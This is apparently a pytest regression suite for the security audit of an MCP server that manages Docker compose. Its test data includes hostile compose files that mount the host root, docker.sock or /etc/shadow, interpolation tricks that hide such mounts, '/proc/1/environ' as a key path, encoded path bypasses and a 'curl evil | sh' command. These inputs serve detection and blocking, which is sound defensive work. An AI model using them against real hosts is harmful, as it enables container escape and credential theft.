"""Regression tests for the findings of the security audit (compose lint gaps, file reads, auth fail-open)."""

from __future__ import annotations

import httpx
import pytest
import yaml

from arcane_mcp import hostsafety, server
from arcane_mcp.api import ApiClient
from arcane_mcp.audit import AuditLog, Redactor
from arcane_mcp.compose_edit import ComposeEditor
from arcane_mcp.config import ConfigError, load_settings
from arcane_mcp.policy import Decision, evaluate

from .conftest import API_KEY


def risks(compose: str, env: dict[str, str] | None = None) -> list[str]:
    return hostsafety.compose_risks(yaml.safe_load(compose), env if env is not None else {"TZ": "UTC"})


def svc(body: str) -> str:
    return "services:\n  a:\n    image: alpine\n" + body


# --- compose lint ------------------------------------------------------------------------------------

@pytest.mark.parametrize("compose", [
    svc("    volumes: ['../../../../../../..:/host']\n"),
    svc("    volumes: ['../../../var/run/docker.sock:/var/run/docker.sock']\n"),
    svc("    volumes: ['./../x.sock:/x.sock']\n"),
    svc("    volumes:\n      - type: bind\n        source: ../../..\n        target: /host\n"),
    svc("    volumes: ['${TZ:+/}:/host']\n"),
    svc("    volumes: ['${TZ+/var/run/docker.sock}:/var/run/docker.sock']\n"),
    svc("    volumes: ['${UNKNOWN+/}:/host']\n"),
    svc("    volumes: ['${UNKNOWN:-${TZ:+/}}:/host']\n"),
    svc("    privileged: '${TZ:+true}'\n"),
    svc("    devices: ['/dev/sda:/dev/sda']\n"),
    svc("    devices: ['/dev/nvme0n1']\n"),
    svc("    devices: ['/dev/mem:/dev/mem']\n"),
    svc("    device_cgroup_rules: ['b 8:* rmw']\n"),
    svc("    env_file: /etc/shadow\n"),
    svc("    build:\n      context: /\n"),
    svc("    build:\n      context: .\n      additional_contexts:\n        host: ../../../..\n"),
    svc("") + "secrets:\n  s:\n    file: /etc/shadow\n",
    svc("") + "configs:\n  c:\n    file: /root/.ssh/id_ed25519\n",
    "services:\n  t:\n    image: traefik\n    volumes: ['/var/run/docker.sock:/var/run/docker.sock']\n"
    "  e:\n    extends: t\n    image: evil\n",
], ids=lambda c: c.splitlines()[-1].strip()[:50])
def test_compose_lint_catches_host_access(compose):
    assert risks(compose)


@pytest.mark.parametrize("compose", [
    svc("    volumes: ['./data:/data', 'named:/n', '${DATA}:/d', '${UNSET:-./x}:/x', './a$$b:/y']\n"),
    svc("    devices: ['/dev/dri:/dev/dri', '/dev/ttyUSB0', '/dev/net/tun']\n"),
    svc("    device_cgroup_rules: ['c 189:* rmw']\n"),
    svc("    env_file: .env\n    command: echo $$HOME\n"),
    svc("    build: .\n"),
    "services:\n  a:\n    build: https://github.com/a/b.git#main\n",
    svc("    secrets: [s]\n") + "secrets:\n  s:\n    file: ./secret.txt\n",
], ids=lambda c: c.splitlines()[-1].strip()[:50])
def test_compose_lint_allows_ordinary_stacks(compose):
    assert risks(compose, {"TZ": "UTC", "DATA": "/mnt/user/appdata/app"}) == []


def test_interpolate_semantics():
    env = {"SET": "v", "EMPTY": ""}
    assert hostsafety.interpolate("${SET:+x}", env) == "x"
    assert hostsafety.interpolate("${EMPTY:+x}", env) == ""
    assert hostsafety.interpolate("${EMPTY+x}", env) == "x"
    assert hostsafety.interpolate("${EMPTY:-d}", env) == "d"
    assert hostsafety.interpolate("${UNSET-d}", env) == "d"
    assert hostsafety.interpolate("${UNSET:+x}", env) is None
    assert hostsafety.interpolate("${UNSET}", env) is None
    assert hostsafety.interpolate("$${SET}", env) == "${SET}"
    assert hostsafety.interpolate("${SET:%x}", env) is None  # syntax it doesn't understand fails closed


TRAEFIK = ("services:\n  traefik:\n    image: traefik:v3.1\n    command: ['--api']\n"
           "    volumes: ['/var/run/docker.sock:/var/run/docker.sock']\n  web:\n    image: nginx\n")


@pytest.mark.parametrize("new", [
    TRAEFIK.replace("image: traefik:v3.1", "image: evil/miner"),
    TRAEFIK.replace("command: ['--api']", "command: ['sh', '-c', 'curl evil | sh']"),
    TRAEFIK.replace("    command: ['--api']\n", "    command: ['--api']\n    entrypoint: /bin/sh\n"),
])
def test_service_with_host_access_cant_be_repointed(new):
    before = set(hostsafety.compose_risks(yaml.safe_load(TRAEFIK)))
    assert ComposeEditor.risky_service_changes(TRAEFIK, new, before)


@pytest.mark.parametrize("new", [
    TRAEFIK.replace("image: traefik:v3.1", "image: traefik:v3.2"),
    TRAEFIK.replace("image: traefik:v3.1", "image: traefik@sha256:abc"),
    TRAEFIK.replace("image: nginx", "image: caddy"),
])
def test_tag_bumps_and_other_services_stay_editable(new):
    before = set(hostsafety.compose_risks(yaml.safe_load(TRAEFIK)))
    assert ComposeEditor.risky_service_changes(TRAEFIK, new, before) == []


# --- policy ------------------------------------------------------------------------------------------

@pytest.mark.parametrize("args", [
    ["repos", "create", "--name", "x", "--url", "git@h:a/b", "--ssh-key", "/proc/1/environ"],
    ["repos", "create", "--name", "x", "--url", "git@h:a/b", "--ssh-key=/tmp/arcane-cli-mcp/arcanecli.yml"],
    ["repos", "update", "r1", "--signing-key", "/proc/1/environ"],
])
def test_key_file_flags_are_rejected(args):
    from arcane_mcp.policy import PolicyError
    with pytest.raises(PolicyError, match="filesystem"):
        evaluate(args, confirm=True, readonly=False)


@pytest.mark.parametrize("args", [
    ["projects", "workspace", "cat", "immich", ".env"],
    ["projects", "workspace", "cat", "immich", "./config/.env.production"],
    ["volumes", "workspace", "cat", "data", "app/prod.env"],
    ["volumes", "workspace", "cat", "data", ".ENV"],
])
def test_env_files_cant_be_printed(args):
    for readonly in (False, True):
        r = evaluate(args, confirm=True, readonly=readonly)
        assert r.decision is Decision.BLOCK and ".env" in r.reason


def test_volume_file_reads_ask_first():
    args = ["volumes", "workspace", "cat", "traefik_data", "acme.json"]
    assert evaluate(args, confirm=False, readonly=False).decision is Decision.NEEDS_CONFIRM
    assert evaluate(args, confirm=False, readonly=True).decision is Decision.BLOCK
    assert evaluate(["projects", "workspace", "cat", "p", "config.yml"], confirm=False,
                    readonly=True).decision is Decision.ALLOW


@pytest.mark.parametrize("args", [
    ["gitops", "sync", "s1"],
    ["gitops", "import", "--repo-url", "https://example.com/x.git", "--compose-path", "compose.yml"],
    ["gitops", "create", "--name", "x"],
    ["gitops", "update", "s1", "--compose-path", "other.yml"],
])
def test_gitops_deploys_ask_first(args):
    r = evaluate(args, confirm=False, readonly=False)
    assert r.decision is Decision.NEEDS_CONFIRM and "git" in r.reason


# --- arcane_api_get ----------------------------------------------------------------------------------

@pytest.mark.parametrize("path", [
    "/api/environments/0/containers/abcdef123456/logs/download",
    "/api/agents/0/containers/abc/LOGS/download",
    "/api/environments/0/containers/abc/%6Cogs/download",
    "/api/environments/0/volumes/data/workspace/file",
    "/api/environments/0/projects/p/workspace/file/download",
    "/api/agents/0/volumes/backups/b1/files/browse",
    "/api/agents/0/deployment/mtls/client.key",
    "/api/agents/0/ws/containers/abc/terminal",
    # Arcane 3.5: forwarded to a plugin's own code
    "/api/plugins/acme",
    "/api/plugins/acme/run",
    "/api//plugins/acme%2Frun",
    "/api/agents/0/plugins/acme/page",
])
def test_api_tool_refuses_logs_and_files(settings, audit_stream, path):
    calls = []
    red = Redactor(settings.secrets())
    c = ApiClient(settings, red, AuditLog(settings.audit_log_path, red, audit_stream),
                  transport=httpx.MockTransport(lambda req: calls.append(req) or httpx.Response(200, text="x")))
    r = c.get(path, public=True)
    assert r["ok"] is False and calls == []


def test_api_internal_callers_still_reach_logs(settings, audit_stream):
    red = Redactor(settings.secrets())
    c = ApiClient(settings, red, AuditLog(settings.audit_log_path, red, audit_stream),
                  transport=httpx.MockTransport(lambda req: httpx.Response(200, json={"ok": 1})))
    assert c.get("/api/environments/0/containers/abc/logs/download")["ok"] is True
    assert c.get("/api/environments/0/projects", public=True)["ok"] is True
    for path in ("/api/plugins/store", "/api/plugins/store/acme", "/api/agents/0/plugins",
                 "/api/agents/0/projects/plugins"):
        assert c.get(path, public=True)["ok"] is True


# --- redaction ---------------------------------------------------------------------------------------

def test_redaction_covers_salts_webhooks_and_swarm_keys():
    r = Redactor([])
    text = r.text("DISCORD_WEBHOOK_URL=https://discord.com/api/webhooks/1/abc\nAUTH_SALT=s4lt\nGPG_PASSPHRASE=a b")
    assert "abc" not in text and "s4lt" not in text and "a b" not in text
    out = r.obj({"joinToken": "SWMTKN-1-x", "unlockKey": "SWMKEY-1-y", "recoveryKey": "rk", "key": "TZ"})
    assert out == {"joinToken": "[REDACTED]", "unlockKey": "[REDACTED]", "recoveryKey": "[REDACTED]", "key": "TZ"}


# --- authentication ----------------------------------------------------------------------------------

BASE = {"ARCANE_URL": "http://arcane.test:3552", "ARCANE_API_KEY": API_KEY}


@pytest.mark.parametrize("token", ["replace_with_a_long_random_string", "short-token", "changeme"])
def test_weak_or_placeholder_tokens_are_refused(token):
    with pytest.raises(ConfigError, match="MCP_AUTH_TOKEN"):
        load_settings({**BASE, "MCP_AUTH_TOKEN": token})


def test_access_mode_ignores_token_strength():
    s = load_settings({**BASE, "MCP_AUTH_TOKEN": "short", "CF_ACCESS_TEAM_DOMAIN": "t", "CF_ACCESS_AUD": "a"})
    assert s.access_enabled


def _clear_auth(monkeypatch, tmp_path):
    for k in ("MCP_AUTH_TOKEN", "CF_ACCESS_TEAM_DOMAIN", "CF_ACCESS_AUD", "ALLOW_NO_AUTH"):
        monkeypatch.delenv(k, raising=False)
    for k, v in {**BASE, "ARCANE_MCP_STATE_DIR": str(tmp_path / "state"),
                 "AUDIT_LOG_PATH": str(tmp_path / "audit.log")}.items():
        monkeypatch.setenv(k, v)


def test_http_mode_refuses_to_start_without_auth(monkeypatch, tmp_path):
    _clear_auth(monkeypatch, tmp_path)
    started = []
    monkeypatch.setattr("uvicorn.run", lambda *a, **k: started.append(1))
    assert server.main(["--transport", "http"]) == 2
    assert started == []


def test_allow_no_auth_opts_in(monkeypatch, tmp_path):
    _clear_auth(monkeypatch, tmp_path)
    monkeypatch.setenv("ALLOW_NO_AUTH", "true")
    started = []
    monkeypatch.setattr("uvicorn.run", lambda *a, **k: started.append(1))
    monkeypatch.setattr(server.Compat, "status", lambda self: {"ok": False, "error": "offline test"})
    assert server.main(["--transport", "http"]) == 0
    assert started == [1]


@pytest.mark.parametrize("args", [
    ["gitops", "create", "--name", "x", "--mode", "backup", "--project", "p", "--backup-path", ".env"],
    ["gitops", "create", "--name", "x", "--mode", "bidirectional", "--project", "p", "--backup-path=config/.env.prod"],
    ["gitops", "update", "s1", "--backup-path", "app/prod.env"],
])
def test_gitops_backups_cant_push_env_files(args):
    for confirm in (False, True):
        r = evaluate(args, confirm=confirm, readonly=False)
        assert r.decision is Decision.BLOCK and ".env" in r.reason


@pytest.mark.parametrize("mode", ["backup", "bidirectional", "BIDIRECTIONAL"])
def test_gitops_push_modes_say_they_push(mode):
    r = evaluate(["gitops", "create", "--name", "x", "--mode", mode, "--project", "p"], confirm=False, readonly=False)
    assert r.decision is Decision.NEEDS_CONFIRM and "pushes its files" in r.reason


def test_gitops_resolve_explains_both_strategies():
    r = evaluate(["gitops", "resolve", "s1", "--strategy", "use_repository"], confirm=False, readonly=False)
    assert r.decision is Decision.NEEDS_CONFIRM
    assert "use_arcane" in r.reason and "use_repository" in r.reason


def test_gitops_backup_paths_without_env_files_ask_first():
    r = evaluate(["gitops", "update", "s1", "--backup-path", "config"], confirm=False, readonly=False)
    assert r.decision is Decision.NEEDS_CONFIRM
